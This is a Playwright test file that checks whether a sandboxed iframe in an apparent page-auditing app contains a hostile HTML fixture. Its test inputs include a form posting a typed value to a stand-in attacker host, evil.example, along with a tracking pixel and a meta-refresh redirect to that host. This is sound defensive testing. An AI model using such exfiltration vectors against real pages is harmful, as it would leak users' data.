// Spec 01 task 6.0: sandbox spike. Re-run after any change to the CSP, headers, the sandbox
// attribute or vite.config.ts (tech.md hard rules).
import { expect, test } from '@playwright/test';
import {
  appState,
  hauntHtml,
  openHarness,
  readFixture,
  readResult,
  recordRequests,
} from './harness-helpers';

const hostile = readFixture('hostile.html');

test.describe('sandbox spike', () => {
  test('a hostile page is audited through the normal pipeline and nothing escapes', async ({
    page,
    baseURL,
  }) => {
    const requests = await recordRequests(page, baseURL ?? '');
    await openHarness(page);
    const before = await appState(page);

    await hauntHtml(page, hostile);
    const payload = await readResult(page);

    const ruleIds = payload.violations.map((r) => r.id);
    expect(ruleIds).toEqual(expect.arrayContaining(['image-alt', 'color-contrast']));
    const rects = payload.violations.flatMap((r) => r.nodes.map((n) => n.rect));
    expect(rects.some((r) => r !== null && r.width > 0 && r.height > 0)).toBe(true);

    const after = await appState(page);
    expect(after.canaries).toEqual([]);
    expect(after).toEqual(before);
    expect(requests.foreign()).toEqual([]);
    // The external <img> is still in the page; the CSP (img-src data:) is what stops it.
    expect(requests.cspBlocked()).toContain('https://evil.example/pixel.png');
  });

  test('the same page unsanitized is still contained by the CSP and the sandbox', async ({
    page,
    baseURL,
  }) => {
    const requests = await recordRequests(page, baseURL ?? '');
    await openHarness(page, '?scenario=unsanitized');
    const before = await appState(page);

    await hauntHtml(page, hostile);
    // Give any escaped script or navigation time to show itself.
    await page.waitForTimeout(2000);

    const after = await appState(page);
    expect(after.canaries).toEqual([]);
    expect(after).toEqual(before);
    // Finding of this spike: neither the CSP nor the sandbox stops <meta http-equiv="refresh">.
    // The frame navigates itself to the target. Only the sanitizer (R1.3) removes it, so this
    // is the one request that may escape on the test-only unsanitized path, and nothing else.
    expect(requests.foreign()).toEqual(['https://evil.example/meta-refresh']);
    expect(requests.cspBlocked()).toContain('https://evil.example/pixel.png');
  });

  test('positive control: a nonce-carrying probe runs, and the frame has an opaque origin', async ({
    page,
  }) => {
    await openHarness(page, '?scenario=probe');
    await hauntHtml(page, '<p>probe</p>');
    await readResult(page);

    const { canaries } = await appState(page);
    expect(canaries).toEqual([
      {
        canary: 'probe-control',
        probe: {
          parentDocument: 'threw',
          localStorage: 'threw',
          cookie: 'threw',
          parentName: 'threw',
        },
      },
    ]);
  });

  test('clicking a link or submitting a form inside the audited page loads nothing (R2.8)', async ({
    page,
    baseURL,
  }) => {
    const requests = await recordRequests(page, baseURL ?? '');
    await openHarness(page);
    await hauntHtml(
      page,
      '<!doctype html><html lang="en"><head><title>t</title></head><body><a id="out" href="https://evil.example/next">Next</a><form action="https://evil.example/submit" method="post"><input id="q" name="q" aria-label="q"><button id="send">Send</button></form></body></html>',
    );
    await readResult(page);

    const frame = page.frameLocator('iframe[title="Audited page"]');
    await frame.locator('#out').click();
    await frame.locator('#q').fill('secret');
    await frame.locator('#send').click();
    await page.waitForTimeout(1000);

    // Still the same document: the link and the form are still there with the typed value.
    await expect(frame.locator('#out')).toBeVisible();
    await expect(frame.locator('#q')).toHaveValue('secret');
    expect(requests.foreign()).toEqual([]);
    expect(requests.all().filter((url) => url.includes('evil.example'))).toEqual([]);
  });
});
